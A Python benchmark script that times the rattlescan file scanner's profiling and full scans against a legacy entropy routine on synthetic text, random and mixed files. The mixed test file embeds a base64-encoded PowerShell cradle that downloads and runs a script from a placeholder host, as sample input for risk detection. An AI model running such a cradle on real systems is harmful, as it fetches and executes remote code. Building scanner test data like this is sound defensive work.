#!/usr/bin/env python3
"""Benchmark the shared ByteMap profile and full scans against the legacy entropy path.

Run with:
    uv run python benchmarks/benchmark_scan.py --size-mb 8 --repeats 3
"""

from __future__ import annotations

import argparse
import base64
import math
import random
import statistics
import tempfile
import time
import tracemalloc
from pathlib import Path

from rattlescan.analysis.profile import build_profile
from rattlescan.context import ScanOptions
from rattlescan.scanner import scan_path


def _legacy_entropy(path: Path, limit: int = 8 * 1024 * 1024) -> float:
    """Replicate the pre-ByteMap entropy extractor (256x bytes.count + 8 blocks)."""
    data = path.open("rb").read(limit)
    if not data:
        return 0.0
    total = len(data)

    def counts(chunk: bytes) -> list[int]:
        return [chunk.count(value) for value in range(256)]

    def entropy(counts_list: list[int], count_total: int) -> float:
        result = 0.0
        for count in counts_list:
            if count:
                probability = count / count_total
                result -= probability * math.log2(probability)
        return result

    value = entropy(counts(data), total)
    blocks = 8
    usable = min(blocks, len(data))
    size = len(data) // usable
    if size:
        for index in range(usable):
            chunk = data[index * size : (index + 1) * size]
            entropy(counts(chunk), len(chunk))
    return value


def _make_files(root: Path, size_mb: int) -> dict[str, Path]:
    size = size_mb * 1024 * 1024
    rng = random.Random(20261230)
    files: dict[str, Path] = {}

    text = root / "text.txt"
    line = b"The quick brown fox jumps over the lazy dog. 0123456789\n"
    text.write_bytes((line * (size // len(line) + 1))[:size])
    files["text"] = text

    random_file = root / "random.bin"
    random_file.write_bytes(rng.randbytes(size))
    files["random"] = random_file

    mixed = root / "mixed.bin"
    command = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')"
    b64 = base64.b64encode(command.encode("utf-16-le")) * 200
    header = (b"header text\n" * 4096)[: 256 * 1024]
    opaque = rng.randbytes(max(0, size - len(header) - len(b64)))
    mixed.write_bytes((header + opaque + b64)[:size])
    files["mixed"] = mixed
    return files


def _median_time(func, repeats: int) -> float:
    values = []
    for _ in range(repeats):
        started = time.perf_counter()
        func()
        values.append(time.perf_counter() - started)
    return statistics.median(values)


def _peak_profile(path: Path) -> tuple[float, int]:
    tracemalloc.start()
    started = time.perf_counter()
    profile = build_profile(path, prefix_limit=256 * 1024)
    elapsed = time.perf_counter() - started
    _current, peak = tracemalloc.get_traced_memory()
    tracemalloc.stop()
    assert profile.error is None
    return elapsed, peak


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--size-mb", type=int, default=8)
    parser.add_argument("--repeats", type=int, default=3)
    parser.add_argument(
        "--legacy", action="store_true", help="Also benchmark the legacy entropy path"
    )
    args = parser.parse_args()
    if args.size_mb < 1 or args.repeats < 1:
        parser.error("--size-mb and --repeats must be positive")

    with tempfile.TemporaryDirectory(prefix="rattlescan-bench-") as tmp:
        root = Path(tmp)
        files = _make_files(root, args.size_mb)
        size = args.size_mb * 1024 * 1024
        options = ScanOptions(plugins=False, use_external_tools=False)
        print(f"File size: {size:,} bytes ({args.size_mb} MiB), repeats: {args.repeats}\n")
        header = (
            f"{'case':<8} {'profile s':>10} {'prof MB/s':>10} {'scan s':>8} {'scan MB/s':>10} "
            f"{'risk':>6} {'peak MiB':>9}"
        )
        if args.legacy:
            header += f" {'legacy s':>9} {'legacy MB/s':>11}"
        print(header)
        print("-" * len(header))
        for name, path in files.items():

            def profile_runner(p: Path = path) -> None:
                build_profile(p, prefix_limit=256 * 1024)

            def scan_runner(p: Path = path):
                return scan_path(p, options)

            profile_time = _median_time(profile_runner, args.repeats)
            scan_time = _median_time(scan_runner, args.repeats)
            _single_profile_time, peak = _peak_profile(path)
            report = scan_runner()
            risk_section = report.get_section("Risk Assessment")
            risk_score = "?"
            if risk_section is not None:
                score_item = risk_section.find("Risk Score")
                if score_item is not None:
                    risk_score = str(score_item.value).split("/", 1)[0]
            line = (
                f"{name:<8} {profile_time:>10.3f} {size / profile_time / 1e6:>10.1f} "
                f"{scan_time:>8.3f} {size / scan_time / 1e6:>10.1f} {risk_score:>6} "
                f"{peak / (1024 * 1024):>9.2f}"
            )
            if args.legacy:
                legacy_time = _median_time(lambda p=path: _legacy_entropy(p), 1)
                line += f" {legacy_time:>9.3f} {size / legacy_time / 1e6:>11.1f}"
            print(line)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
